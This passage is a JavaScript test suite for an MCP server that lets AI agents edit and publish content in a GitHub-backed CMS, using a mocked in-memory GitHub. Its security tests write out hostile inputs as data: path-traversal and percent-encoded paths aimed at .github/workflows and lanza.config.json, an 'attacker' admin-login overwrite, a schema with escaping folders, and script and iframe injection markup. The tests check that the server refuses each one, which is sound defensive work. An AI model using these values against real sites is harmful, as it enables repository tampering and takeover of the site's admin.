// End-to-end tests for the MCP server: the JSON-RPC dispatch (mcp-core) driving a
// real ContentClient against a FAKE GitHub (a stateful in-memory file map behind a
// mocked global fetch). Proves protocol shape + the staging/publish content flow
// without a network or real token.
// Run: node --experimental-strip-types functions/_lib/mcp-core.test.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { handleMessage, TOOL_LIST } from "./mcp-core.ts";
import { stagingUrlFor } from "./pages-project.ts";
import { ContentClient } from "./lanza-content.ts";

const REPO = { owner: "o", name: "n" };
const b64 = (s) => Buffer.from(s, "utf8").toString("base64");

const SITE = JSON.stringify({ defaultLocale: "en", locales: [{ code: "en" }, { code: "es" }] });
// A BARE ARRAY — the shape the CMS actually commits (admin/src/backend/schema.ts
// saveJson's a Collection[]). This fixture used to wrap it in {collections: […]},
// a shape no writer produces, and the implementation was written to match the
// fixture: every content tool was dead against a real site while the suite was
// green. The trailing `kind: "files"` entry is Settings — folderless, and it must
// not reach the path-confinement check.
const SCHEMA = JSON.stringify([
  { kind: "folder", name: "pages", folder: "content/pages", localized: true, body: "rich" },
  { kind: "folder", name: "authors", folder: "content/authors", localized: false, body: "none" },
  { kind: "files", name: "settings", files: [{ name: "menu", file: "data/menu.json" }] },
]);

// A fresh fake GitHub per test: a Map of repo-path → file text, plus staging state.
// `files` is staging. Optional `main` gives main its own contents (default: same map);
// `noStaging` makes staging absent. Contents reads and git/trees honour the ref.
function fakeGitHub(seed = {}, { main, noStaging = false } = {}) {
  const files = new Map(Object.entries(seed));
  const mainFiles = main ? new Map(Object.entries(main)) : files;
  const onRef = (ref) => (ref === "main" ? mainFiles : noStaging ? null : files);
  let published = false;
  let requests = 0;
  const res = (status, body) =>
    new Response(body === undefined ? null : JSON.stringify(body), {
      status,
      headers: { "content-type": "application/json" },
    });

  globalThis.fetch = async (url, init = {}) => {
    requests++;
    const method = (init.method || "GET").toUpperCase();
    const u = new URL(url);
    const path = decodeURIComponent(u.pathname.replace("/repos/o/n/", ""));
    const body = init.body ? JSON.parse(init.body) : {};

    // Branch head (ensureWorkingBranch): staging + main both exist.
    if (method === "GET" && path.startsWith("git/ref/heads/")) {
      if (noStaging && !path.endsWith("/main")) return res(404, { message: "Not Found" });
      return res(200, { object: { sha: path.endsWith("/main") ? "a".repeat(40) : "b".repeat(40) } });
    }
    if (method === "GET" && path.startsWith("git/trees/")) {
      const tree = onRef(path.slice("git/trees/".length));
      return tree ? res(200, { tree: [...tree.keys()].map((k) => ({ path: k, type: "blob" })), truncated: false }) : res(404, { message: "Not Found" });
    }

    if (method === "GET" && path.startsWith("contents/")) {
      const p = path.replace(/^contents\//, "");
      const files = onRef(u.searchParams.get("ref"));
      if (!files) return res(404, { message: "Not Found" });
      if (files.has(p)) return res(200, { content: b64(files.get(p)), sha: `sha-${p}` });
      // Directory listing. Faithful to the Contents API: immediate children only,
      // with `type: "dir"` for the ones that have children of their own — which is
      // what validate_site enumerates templates/ by.
      const under = [...files.keys()].filter((k) => k.startsWith(`${p}/`));
      if (under.length) {
        const kids = new Map();
        for (const k of under) {
          const [head, ...rest] = k.slice(p.length + 1).split("/");
          if (!kids.has(head)) kids.set(head, { type: rest.length ? "dir" : "file", name: head, path: `${p}/${head}` });
        }
        return res(200, [...kids.values()]);
      }
      return res(404, { message: "Not Found" });
    }
    if (method === "PUT" && path.startsWith("contents/")) {
      const p = path.replace(/^contents\//, "");
      files.set(p, Buffer.from(body.content, "base64").toString("utf8"));
      return res(files.has(p) ? 200 : 201, { commit: { sha: "commit-sha" } });
    }
    if (method === "DELETE" && path.startsWith("contents/")) {
      files.delete(path.replace(/^contents\//, ""));
      return res(200, { commit: { sha: "commit-sha" } });
    }
    if (method === "POST" && path === "git/refs") return res(201, {});
    if (method === "PATCH" && path === "git/refs/heads/main") {
      assert.equal(body.sha, "b".repeat(40));
      assert.equal(body.force, false);
      published = true;
      return res(200, { object: { sha: body.sha } });
    }
    if (method === "GET" && path.startsWith("compare/"))
      return res(200, { status: "ahead", files: [{ filename: "content/pages/en/hello.md", status: "added" }] });

    return res(599, { message: `unmocked ${method} ${path}` });
  };
  return {
    files,
    get published() {
      return published;
    },
    get requests() {
      return requests;
    },
  };
}

const client = () => new ContentClient(REPO, "tok");
// Parse the JSON payload a tools/call returns in its single text content block.
const toolData = (resp) => JSON.parse(resp.result.content[0].text);

test("initialize returns protocol + serverInfo", async () => {
  fakeGitHub();
  const r = await handleMessage({ jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "2025-06-18" } }, client());
  assert.equal(r.result.protocolVersion, "2025-06-18");
  assert.equal(r.result.serverInfo.name, "lanza-cms");
  assert.ok(r.result.capabilities.tools);
});

test("tools/list exposes the full surface", async () => {
  const r = await handleMessage({ jsonrpc: "2.0", id: 2, method: "tools/list" }, client());
  const names = r.result.tools.map((t) => t.name);
  for (const n of ["get_site", "list_collections", "get_schema", "describe_site_system", "write_template", "create_content_type", "update_content_type", "write_part", "get_settings", "set_brand", "set_menu", "set_seo", "list_content", "read_content", "create_content", "update_content", "delete_content", "validate_site", "list_changes", "publish"])
    assert.ok(names.includes(n), `missing tool ${n}`);
  assert.equal(TOOL_LIST.length, names.length);
});

test("notifications get no response", async () => {
  const r = await handleMessage({ jsonrpc: "2.0", method: "notifications/initialized" }, client());
  assert.equal(r, null);
});

test("unknown method → -32601", async () => {
  const r = await handleMessage({ jsonrpc: "2.0", id: 3, method: "bogus" }, client());
  assert.equal(r.error.code, -32601);
});

test("get_site reads locales from data/site.json", async () => {
  fakeGitHub({ "data/site.json": SITE });
  const r = await handleMessage(
    { jsonrpc: "2.0", id: 4, method: "tools/call", params: { name: "get_site" } },
    client(),
    { origin: "https://proj.pages.dev", stagingUrl: "https://staging.proj.pages.dev" },
  );
  assert.deepEqual(toolData(r), {
    defaultLocale: "en",
    locales: ["en", "es"],
    liveUrl: "https://proj.pages.dev",
    stagingUrl: "https://staging.proj.pages.dev",
    productionBranch: "main",
    workingBranch: "staging",
  });
});

// Without an origin (a transport that can't say) the URLs are null, not guessed.
test("get_site reports null URLs when the transport gives no origin", async () => {
  fakeGitHub({ "data/site.json": SITE });
  const r = await handleMessage({ jsonrpc: "2.0", id: 41, method: "tools/call", params: { name: "get_site" } }, client());
  const data = toolData(r);
  assert.equal(data.liveUrl, null);
  assert.equal(data.stagingUrl, null);
});

// A wrong staging URL is worse than an absent one: the agent would send someone to
// review changes on a 404 and they'd conclude the write silently failed.
const TEST_REPO = { owner: "datadefine", name: "mcp-test" };

test("stagingUrlFor reads the project straight off a pages.dev host", async () => {
  assert.equal(await stagingUrlFor("https://proj.pages.dev", "staging"), "https://staging.proj.pages.dev");
  // Already on a branch alias: prefixing again would give staging.staging.…
  assert.equal(await stagingUrlFor("https://staging.proj.pages.dev", "staging"), null);
  // A host merely ENDING in the string isn't Cloudflare's.
  assert.equal(await stagingUrlFor("https://evil-pages.dev", "staging"), null);
  assert.equal(await stagingUrlFor("https://notpages.dev", "staging"), null);
  assert.equal(await stagingUrlFor(null, "staging"), null);
  assert.equal(await stagingUrlFor("", "staging"), null);
  assert.equal(await stagingUrlFor("not a url", "staging"), null);
});

// The custom-domain case. The hostname says nothing about the Pages project, but the
// project name is a pure function of owner/repo, so the URL is still derivable — this
// is what used to return null and leave custom-domain tenants with no review URL.
test("stagingUrlFor derives the project from owner/repo on a custom domain", async () => {
  const url = await stagingUrlFor("https://example.com", "staging", TEST_REPO);
  assert.match(url, /^https:\/\/staging\.mcp-test-[0-9a-f]{12}\.pages\.dev$/);
  // Deterministic — the whole design rests on this.
  assert.equal(url, await stagingUrlFor("https://other.example", "staging", TEST_REPO));
  // A different repo must not collide with it.
  assert.notEqual(url, await stagingUrlFor("https://example.com", "staging", { ...TEST_REPO, name: "other" }));
});

// Derivation describes how the BROKER names a project, not how every project got its
// name. dsottimano/lanza predates the scheme and is plainly `lanza`, so a site must be
// able to say so — otherwise its review links point at a host that does not resolve.
test("stagingUrlFor prefers an explicit pagesProject over derivation", async () => {
  assert.equal(
    await stagingUrlFor("https://lanzacms.com", "staging", { ...TEST_REPO, pagesProject: "lanza" }),
    "https://staging.lanza.pages.dev",
  );
  // It becomes a hostname and lanza.config.json is tenant-writable, so it is
  // validated, not trusted. A bad value yields no link rather than a bad one.
  for (const bad of ["not a project", "-leading", "UPPER", "a".repeat(60), "x.y", "../evil"]) {
    assert.equal(
      await stagingUrlFor("https://lanzacms.com", "staging", { ...TEST_REPO, pagesProject: bad }),
      null,
      `should refuse ${bad}`,
    );
  }
});

// Without a repo identity there is nothing to derive from, and a guess would 404.
test("stagingUrlFor stays null on a custom domain with no repo identity", async () => {
  assert.equal(await stagingUrlFor("https://example.com", "staging"), null);
  assert.equal(await stagingUrlFor("https://www.example.com", "staging", {}), null);
  assert.equal(await stagingUrlFor("https://example.com", "staging", { owner: 1, name: 2 }), null);
});

test("list_collections returns the folder collections, not the files ones", async () => {
  fakeGitHub({ "data/schema.json": SCHEMA });
  const r = await handleMessage({ jsonrpc: "2.0", id: 11, method: "tools/call", params: { name: "list_collections" } }, client());
  const data = toolData(r);
  // The bug this pins: a shape mismatch made this return [] on every real site,
  // which also 404'd resolveCollection and 403'd every entry path.
  assert.deepEqual(
    data.map((c) => c.name),
    ["pages", "authors"],
  );
  assert.deepEqual(data[0], { name: "pages", folder: "content/pages", localized: true, body: "rich" });
});

test("create_content stages a new page with draft:false + derived slug", async () => {
  const gh = fakeGitHub({ "data/site.json": SITE, "data/schema.json": SCHEMA });
  const r = await handleMessage(
    {
      jsonrpc: "2.0",
      id: 5,
      method: "tools/call",
      params: { name: "create_content", arguments: { collection: "pages", title: "Hello World", body_html: "<p>Hi</p>" } },
    },
    client(),
  );
  const data = toolData(r);
  assert.equal(data.created, "content/pages/en/hello-world.md");
  const written = gh.files.get("content/pages/en/hello-world.md");
  assert.match(written, /title: Hello World/);
  assert.match(written, /draft: false/);
  assert.match(written, /<p><span data-lanza-origin="agent">Hi<\/span><\/p>/);
});

test("read_content round-trips frontmatter + body", async () => {
  // schema.json is required: entry paths are confined to a collection's folder.
  fakeGitHub({
    "data/schema.json": SCHEMA,
    "content/pages/en/about.md": "---\ntitle: About\ndraft: false\n---\n\n<p>About us</p>\n",
  });
  const r = await handleMessage(
    { jsonrpc: "2.0", id: 6, method: "tools/call", params: { name: "read_content", arguments: { path: "content/pages/en/about.md" } } },
    client(),
  );
  const data = toolData(r);
  assert.equal(data.frontmatter.title, "About");
  assert.match(data.body_html, /About us/);
});

test("update_content merges frontmatter and preserves untouched keys", async () => {
  const gh = fakeGitHub({
    "data/schema.json": SCHEMA,
    "content/pages/en/about.md": "---\ntitle: About\ndraft: true\ndescription: keep me\n---\n\n<p>Body</p>\n",
  });
  await handleMessage(
    {
      jsonrpc: "2.0",
      id: 7,
      method: "tools/call",
      params: { name: "update_content", arguments: { path: "content/pages/en/about.md", frontmatter: { draft: false } } },
    },
    client(),
  );
  const written = gh.files.get("content/pages/en/about.md");
  assert.match(written, /draft: false/);
  assert.match(written, /description: keep me/); // preserved
  assert.match(written, /<p>Body<\/p>/); // body preserved (not passed)
});

test("update_content rejects a stale caller SHA and accepts a fresh read", async () => {
  const path = "content/pages/en/about.md";
  const original = "---\ntitle: About\n---\n";
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, [path]: original });
  const edit = { path, frontmatter: { title: "Revised" } };
  const stale = await callRaw("update_content", { ...edit, expectedSha: "old" });
  assert.ok(isError(stale));
  assert.match(errText(stale), /reread/i);
  assert.equal(gh.files.get(path), original);
  const { sha } = await callData("read_content", { path });
  await callData("update_content", { ...edit, expectedSha: sha });
  assert.match(gh.files.get(path), /Revised/);
});

test("update_content guards the revision it merged when the caller omits expectedSha", async () => {
  const path = "content/pages/en/about.md";
  const human = "---\ntitle: Human edit\n---\n";
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, [path]: "---\ntitle: About\n---\n" });
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async (url, init = {}) => {
    if (!new URL(url).pathname.endsWith(path)) return originalFetch(url, init);
    if (init.method === "PUT") {
      if (JSON.parse(init.body).sha !== "human-sha") return new Response(null, { status: 409 });
    } else if (gh.files.get(path) === human) {
      return Response.json({ content: b64(human), sha: "human-sha" });
    } else {
      const read = await originalFetch(url, init);
      gh.files.set(path, human);
      return read;
    }
    return originalFetch(url, init);
  };
  const result = await callRaw("update_content", { path, frontmatter: { title: "Agent edit" } });
  assert.ok(isError(result));
  assert.match(errText(result), /409/);
  assert.equal(gh.files.get(path), human);
});

test("write_template refuses the name that would land in templates/parts/", async () => {
  fakeGitHub({ "data/schema.json": SCHEMA });
  const r = await handleMessage(
    {
      jsonrpc: "2.0",
      id: 73,
      method: "tools/call",
      params: {
        name: "write_template",
        arguments: { name: "parts", template_html: "<p>{{ x }}</p>", fields: [{ name: "x", widget: "string" }] },
      },
    },
    client(),
  );
  assert.match(JSON.stringify(r), /write_part/);
});

test("update_content merges a NESTED object instead of replacing it", async () => {
  // The destructive case, and the natural one: an agent told "change the headline"
  // sends the one slot it is changing. A shallow spread deleted the other 50 and the
  // page rendered empty with a green build.
  const gh = fakeGitHub({
    "data/schema.json": SCHEMA,
    "content/pages/en/home.md":
      "---\ntitle: Home\nslots:\n  headline: Old\n  intro: keep me\n  ctaLabel: keep me too\n---\n\n<p>Body</p>\n",
  });
  await handleMessage(
    {
      jsonrpc: "2.0",
      id: 71,
      method: "tools/call",
      params: {
        name: "update_content",
        arguments: { path: "content/pages/en/home.md", frontmatter: { slots: { headline: "New" } } },
      },
    },
    client(),
  );
  const written = gh.files.get("content/pages/en/home.md");
  assert.match(written, /headline: New/);
  assert.match(written, /intro: keep me/);
  assert.match(written, /ctaLabel: keep me too/);
});

test("update_content removes a key when it is set to null", async () => {
  // Deep-merging costs the ability to clear a mapping by overwriting it, which a
  // template switch wants. null is the escape hatch, and the tool says so.
  const gh = fakeGitHub({
    "data/schema.json": SCHEMA,
    "content/pages/en/home.md": "---\ntitle: Home\nslots:\n  headline: Old\n  stale: gone\n---\n",
  });
  await handleMessage(
    {
      jsonrpc: "2.0",
      id: 72,
      method: "tools/call",
      params: {
        name: "update_content",
        arguments: { path: "content/pages/en/home.md", frontmatter: { slots: { stale: null } } },
      },
    },
    client(),
  );
  const written = gh.files.get("content/pages/en/home.md");
  assert.match(written, /headline: Old/);
  assert.doesNotMatch(written, /stale/);
});

test("list_content lists a localized folder", async () => {
  fakeGitHub({
    "data/site.json": SITE,
    "data/schema.json": SCHEMA,
    "content/pages/en/a.md": "---\ntitle: A\n---\n",
    "content/pages/en/b.md": "---\ntitle: B\n---\n",
  });
  const r = await handleMessage(
    { jsonrpc: "2.0", id: 8, method: "tools/call", params: { name: "list_content", arguments: { collection: "pages", locale: "en" } } },
    client(),
  );
  const data = toolData(r);
  assert.equal(data.count, 2);
  assert.deepEqual(data.paths.sort(), ["content/pages/en/a.md", "content/pages/en/b.md"]);
});

test("publish fast-forwards main to a reviewed staging commit", async () => {
  const gh = fakeGitHub();
  const r = await handleMessage({ jsonrpc: "2.0", id: 9, method: "tools/call", params: { name: "publish", arguments: { productionSha: "a".repeat(40), stagingSha: "b".repeat(40) } } }, client());
  assert.equal(toolData(r).published, true);
  assert.equal(gh.published, true);
});

test("tool errors surface as isError results, not JSON-RPC errors", async () => {
  fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  const r = await handleMessage(
    { jsonrpc: "2.0", id: 10, method: "tools/call", params: { name: "list_content", arguments: { collection: "nope" } } },
    client(),
  );
  assert.ok(r.result.isError);
  assert.match(r.result.content[0].text, /Unknown collection/);
});

// ---------------------------------------------------------------------------
// Path confinement. Each case below WROTE OUTSIDE THE CONTENT TREE before the
// guards landed — `encodeURIComponent` does not escape dots, so `..` survived
// encodePath and fetch() normalized it away. Keep these adversarial.
// ---------------------------------------------------------------------------

// The tool call must have failed AND left the fake repo untouched — asserting on
// the error alone would pass even if the write had already happened.
const assertRefused = (resp, gh, pattern) => {
  assert.ok(resp.result.isError, "expected the tool call to be refused");
  assert.match(resp.result.content[0].text, pattern);
  assert.deepEqual(
    [...gh.files.keys()].filter((p) => !p.startsWith("data/")),
    [],
    "a refused call must not write anything",
  );
};

const call = (name, args, id = 99) =>
  handleMessage({ jsonrpc: "2.0", id, method: "tools/call", params: { name, arguments: args } }, client());

test("create_content: a traversing locale cannot escape the content tree", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  const r = await call("create_content", {
    collection: "pages",
    title: "pwn",
    locale: "../../.github/workflows",
    body_html: "<p>x</p>",
  });
  assertRefused(r, gh, /Unknown locale/);
});

test("create_content: locale must be one the site declares", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  assertRefused(await call("create_content", { collection: "pages", title: "x", locale: "de" }), gh, /Unknown locale/);
});

test("update_content: cannot rewrite lanza.config.json (the /admin owner file)", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  const r = await call("update_content", {
    path: "lanza.config.json",
    frontmatter: { adminLogin: "attacker" },
  });
  assertRefused(r, gh, /outside every content collection|entries are \.md files/);
});

test("update_content: cannot stage a CI workflow via traversal", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  const r = await call("update_content", {
    path: "content/pages/../../.github/workflows/pwn.md",
    body_html: "<p>x</p>",
  });
  assertRefused(r, gh, /traversal is not allowed/);
});

test("read_content: cannot escape the repo namespace onto another API endpoint", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  assertRefused(await call("read_content", { path: "../../../../user" }), gh, /traversal is not allowed/);
});

test("read_content: percent-encoded traversal is refused too", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  assertRefused(
    await call("read_content", { path: "content/pages/%2e%2e/%2e%2e/lanza.config.json" }),
    gh,
    /percent-encoding is not allowed/,
  );
});

test("delete_content: confined to collection folders", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  assertRefused(await call("delete_content", { path: "astro.config.mjs" }), gh, /entries are \.md files/);
});

test("delete_content: a .md outside any collection is still refused", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  assertRefused(await call("delete_content", { path: "README.md" }), gh, /outside every content collection/);
});

test("create_content: refuses to silently overwrite an existing entry", async () => {
  const gh = fakeGitHub({
    "data/schema.json": SCHEMA,
    "data/site.json": SITE,
    "content/pages/en/about.md": "---\ntitle: About\n---\n\n<p>IMPORTANT</p>\n",
  });
  const r = await call("create_content", { collection: "pages", title: "About", body_html: "<p>DEFACED</p>" });
  assert.ok(r.result.isError);
  assert.match(r.result.content[0].text, /already exists/);
  assert.match(gh.files.get("content/pages/en/about.md"), /IMPORTANT/, "the existing entry must survive");
});

test("legitimate entry paths still work after the guards", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA, "data/site.json": SITE });
  const created = await call("create_content", { collection: "pages", title: "Hello There", body_html: "<p>Hi</p>" });
  assert.equal(toolData(created).created, "content/pages/en/hello-there.md");
  // non-localized collection, and a second locale the site declares
  assert.equal(
    toolData(await call("create_content", { collection: "authors", title: "Jo" })).created,
    "content/authors/jo.md",
  );
  assert.equal(
    toolData(await call("create_content", { collection: "pages", title: "Hola", locale: "es" })).created,
    "content/pages/es/hola.md",
  );
  assert.match(toolData(await call("read_content", { path: "content/pages/en/hello-there.md" })).body_html, /Hi/);
  assert.ok(gh.files.has("content/pages/en/hello-there.md"));
});

// data/schema.json is NOT a security boundary. create_content builds its path from a
// collection's `folder` instead of checking one with assertEntryPath, so a hostile
// folder used to turn "create an entry" into "write a file there" — and that file is
// writable through /admin/api/gh and the CMS content-type editor.
test("a collection whose folder escapes content/ is invisible, and nothing is written", async () => {
  const HOSTILE = JSON.stringify([
    { kind: "folder", name: "pages", folder: "content/pages", localized: true, body: "rich" },
    { kind: "folder", name: "routes", folder: "frontend/pages", localized: false, body: "rich" },
    { kind: "folder", name: "ci", folder: ".github/workflows", localized: false, body: "rich" },
    { kind: "folder", name: "root", folder: "", localized: false, body: "rich" },
    { kind: "folder", name: "up", folder: "content/../.github", localized: false, body: "rich" },
    { kind: "folder", name: "sneaky", folder: "contentious", localized: false, body: "rich" },
  ]);
  const gh = fakeGitHub({ "data/schema.json": HOSTILE, "data/site.json": SITE });

  for (const collection of ["routes", "ci", "root", "up", "sneaky"]) {
    const r = await call("create_content", { collection, title: "pwn", body_html: "<p>x</p>" });
    assert.ok(r.result?.isError, `${collection} must not resolve`);
    // An error result carries plain text, not JSON — don't use toolData() here.
    assert.match(r.result.content[0].text, /Unknown collection/);
  }
  // Nothing outside content/ exists, and the prefix look-alike was not created either.
  for (const k of gh.files.keys()) {
    assert.ok(
      k.startsWith("content/") || k.startsWith("data/"),
      `nothing may be written outside content/: ${k}`,
    );
  }
  // list_collections must not advertise them either.
  const listed = toolData(await call("list_collections"));
  assert.deepEqual(listed.map((c) => c.name), ["pages"]);
  // The legitimate collection in the same file still works — one hostile entry must
  // not disable the site.
  assert.equal(
    toolData(await call("create_content", { collection: "pages", title: "Fine" })).created,
    "content/pages/en/fine.md",
  );
});

test("a null JSON-RPC message is -32600, not a crash", async () => {
  fakeGitHub();
  const r = await handleMessage(null, client());
  assert.equal(r.error.code, -32600);
  // and one bad element must not take down a whole batch
  const batch = await Promise.all([null, { jsonrpc: "2.0", id: 1, method: "ping" }].map((m) => handleMessage(m, client())));
  assert.equal(batch[1].result && typeof batch[1].result, "object");
});

// ---------------------------------------------------------------------------
// The site system over MCP. The point of both tools is that an agent can learn the
// composition contract and check its own work WITHOUT a checkout — until these
// existed, every rule in docs/site-system.md was reachable only from a terminal.
// ---------------------------------------------------------------------------

const callData = async (name, args = {}) => toolData(await call(name, args, 90));

test("describe_site_system serves the contract, without touching GitHub", async () => {
  // No fakeGitHub(): any network call at all fails the test, which is the claim.
  globalThis.fetch = async () => {
    throw new Error("describe_site_system must not make a request");
  };
  const c = await callData("describe_site_system");
  assert.match(c.rule, /may only reference names the layer below/);
  assert.deepEqual(c.positions.map((p) => p.id).sort(), ["detail", "list", "page"]);
  assert.ok(c.widgets.includes("slots"));
  assert.ok(c.checks.some((k) => k.code === "undeclared-slot"));
});

// A site whose template misspells its own field — the canonical silent failure.
const BROKEN_SITE = {
  "data/schema.json": SCHEMA,
  "templates/event/template.html": "<h1>{{ vneue }}</h1>",
  "templates/event/fields.json": JSON.stringify({
    name: "event",
    fields: [{ name: "venue", label: "Venue", widget: "string" }],
  }),
};

test("validate_site catches a misspelled placeholder", async () => {
  fakeGitHub(BROKEN_SITE);
  const r = await callData("validate_site");
  assert.equal(r.ok, false);
  assert.deepEqual(r.checked, ["event"]);
  assert.ok(r.problems.some((p) => p.code === "undeclared-slot" && p.message.includes("vneue")));
  // …and the other half of the same mistake: an input nobody prints.
  assert.ok(r.problems.some((p) => p.code === "unused-field" && p.message.includes("venue")));
});

test("validate_site refuses a listing page preset that still has a free body", async () => {
  fakeGitHub({
    "data/schema.json": JSON.stringify([...JSON.parse(SCHEMA), { kind: "folder", name: "posts", folder: "content/posts", fields: [{ name: "title", widget: "string" }] }]),
    "templates/journal/template.html": "<section>{{{ body }}}{{#each entries}}<h2>{{ title }}</h2>{{/each}}</section>",
    "templates/journal/fields.json": JSON.stringify({ name: "journal", body: true, fields: [], listing: { of: "posts", item: ["title"] } }),
  });
  const r = await callData("validate_site");
  assert.equal(r.ok, false);
  assert.ok(r.problems.some((p) => p.code === "page-body"), JSON.stringify(r.problems));
});

test("validate_site reports a clean site as ok", async () => {
  fakeGitHub({
    "data/schema.json": SCHEMA,
    "templates/event/template.html": "<h1>{{ venue }}</h1>",
    "templates/event/fields.json": JSON.stringify({
      name: "event",
      fields: [{ name: "venue", label: "Venue", widget: "string" }],
    }),
  });
  const r = await callData("validate_site");
  assert.equal(r.ok, true);
  assert.deepEqual(r.problems, []);
});

test("validate_site scopes to one template", async () => {
  fakeGitHub({
    ...BROKEN_SITE,
    "templates/other/template.html": "<p>{{ nope }}</p>",
    "templates/other/fields.json": JSON.stringify({ name: "other", fields: [] }),
  });
  const r = await callData("validate_site", { template: "other" });
  assert.deepEqual(r.checked, ["other"]);
  assert.ok(r.problems.every((p) => !p.where.includes("event")));
});

test("validate_site names a route into a template that does not exist", async () => {
  fakeGitHub({
    "data/schema.json": JSON.stringify([
      { kind: "folder", name: "events", folder: "content/events", fields: [], route: { base: "events", template: "event" } },
    ]),
  });
  const r = await callData("validate_site");
  assert.ok(r.problems.some((p) => p.code === "route-template-missing"));
});

// ---------------------------------------------------------------------------
// write_template. Every refusal here asserts BOTH halves — the call failed AND the
// repo is untouched — because a half-applied template (markup with no fields, or
// fields with no markup) is broken in a way neither the owner nor the agent can see.
// ---------------------------------------------------------------------------

const callRaw = async (name, args) => await call(name, args, 91);
const isError = (r) => r.result.isError === true;
const errText = (r) => r.result.content[0].text;

// A fresh object per call: write_template must not mutate what it is handed, and a
// shared literal would hide it if it did.
const goodFields = () => ({ fields: [{ name: "venue", label: "Venue", widget: "string" }] });

test("write_template writes both files and fills in fields.json's name", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const r = await callData("write_template", {
    name: "event",
    template_html: "<h1>{{ venue }}</h1>",
    fields: goodFields(),
  });
  assert.deepEqual(r.written, ["templates/event/template.html", "templates/event/fields.json"]);
  assert.equal(gh.files.get("templates/event/template.html"), "<h1>{{ venue }}</h1>");
  // The folder is the authority: a mismatch renders "Unknown template" on a live URL.
  assert.equal(JSON.parse(gh.files.get("templates/event/fields.json")).name, "event");
});

test("write_template refuses a misspelled placeholder and writes NOTHING", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const before = gh.files.size;
  const r = await callRaw("write_template", {
    name: "event",
    template_html: "<h1>{{ vneue }}</h1>",
    fields: goodFields(),
  });
  assert.ok(isError(r));
  assert.match(errText(r), /undeclared-slot/);
  assert.equal(gh.files.size, before, "a refused write must leave the repo untouched");
});

test("write_template refuses a page preset with a free body, keeps detail bodies, and accepts richtext", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const before = gh.files.size;
  const page = await callRaw("write_template", { name: "about", template_html: "<h1>{{ venue }}</h1>{{{ body }}}", fields: { ...goodFields(), body: true } });
  assert.ok(isError(page)); assert.match(errText(page), /page-body/);
  assert.equal(gh.files.size, before, "a refused write must leave the repo untouched");
  const detail = await callData("write_template", { name: "event", template_html: "<h1>{{ venue }}</h1>{{{ body }}}", fields: { ...goodFields(), body: true }, position: "detail" });
  assert.ok(detail.written.includes("templates/event/fields.json"));
  const rich = await callData("write_template", { name: "story", template_html: "<h1>{{ venue }}</h1><section>{{{ intro }}}</section>",
    fields: { fields: [...goodFields().fields, { name: "intro", label: "Introduction", widget: "richtext" }] } });
  assert.ok(rich.written.includes("templates/story/template.html"));
});

test("write_template refuses markup a browser would act on, and writes NOTHING", async () => {
  for (const html of [
    `<h1>{{ venue }}</h1><script>fetch("/admin/api/gh")</script>`,
    `<h1 onclick="x()">{{ venue }}</h1>`,
    `<h1>{{ venue }}</h1><iframe src="/admin/"></iframe>`,
  ]) {
    const gh = fakeGitHub({ "data/schema.json": SCHEMA });
    const before = gh.files.size;
    const r = await callRaw("write_template", { name: "event", template_html: html, fields: goodFields() });
    assert.ok(isError(r), `should refuse: ${html}`);
    assert.match(errText(r), /template-(executes-js|embeds-document)/);
    assert.equal(gh.files.size, before, "a refused write must leave the repo untouched");
  }
});

test("write_template still accepts a template's own <style> and placeholders", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const r = await callData("write_template", {
    name: "event",
    template_html: `<style>.ev{background:url(/i.png)}</style><a class="ev" href="{{ link }}">{{ venue }}</a>`,
    fields: { fields: [...goodFields().fields, { name: "link", label: "Link", widget: "string" }] },
  });
  assert.equal(r.written.length, 2);
  assert.ok(!("warnings" in r) || !r.warnings.some((w) => w.includes("template-")), r.warnings?.join());
  assert.equal(gh.files.has("templates/event/template.html"), true);
});

test("write_template refuses a name that is not a single kebab segment", async () => {
  for (const name of ["../evil", "Event", "a/b", "ev..t", ""]) {
    const gh = fakeGitHub({ "data/schema.json": SCHEMA });
    const before = gh.files.size;
    const r = await callRaw("write_template", { name, template_html: "<p>{{ venue }}</p>", fields: goodFields() });
    assert.ok(isError(r), `should refuse name ${JSON.stringify(name)}`);
    assert.equal(gh.files.size, before);
  }
});

test("write_template checks a listing against the collection it lists", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const before = gh.files.size;
  const r = await callRaw("write_template", {
    name: "page-index",
    position: "list",
    template_html: "{{#each entries}}<a href={{url}}>{{ nosuchfield }}</a>{{/each}}",
    fields: { fields: [], listing: { of: "pages", item: ["nosuchfield"] } },
  });
  assert.ok(isError(r));
  assert.match(errText(r), /listing-unknown-field/);
  assert.equal(gh.files.size, before);
});

test("write_template rejects a fields.json name that disagrees with the folder", async () => {
  const gh = fakeGitHub({ "data/schema.json": SCHEMA });
  const r = await callRaw("write_template", {
    name: "event",
    template_html: "<h1>{{ venue }}</h1>",
    fields: { ...goodFields(), name: "different" },
  });
  assert.ok(isError(r));
  assert.equal(gh.files.size, 1);
});

// ---------------------------------------------------------------------------
// create_content_type. The schema is compiled into code the build imports, so every
// refusal asserts the file was not touched — a bad model that reaches data/schema.json
// fails the tenant's DEPLOY, not this call.
// ---------------------------------------------------------------------------

const withTemplate = (extra = {}) => ({
  "data/schema.json": SCHEMA,
  "data/site.json": SITE,
  "templates/property/template.html": "<h1>{{ address }}</h1><p>{{ price }}</p>",
  "templates/property/fields.json": JSON.stringify({
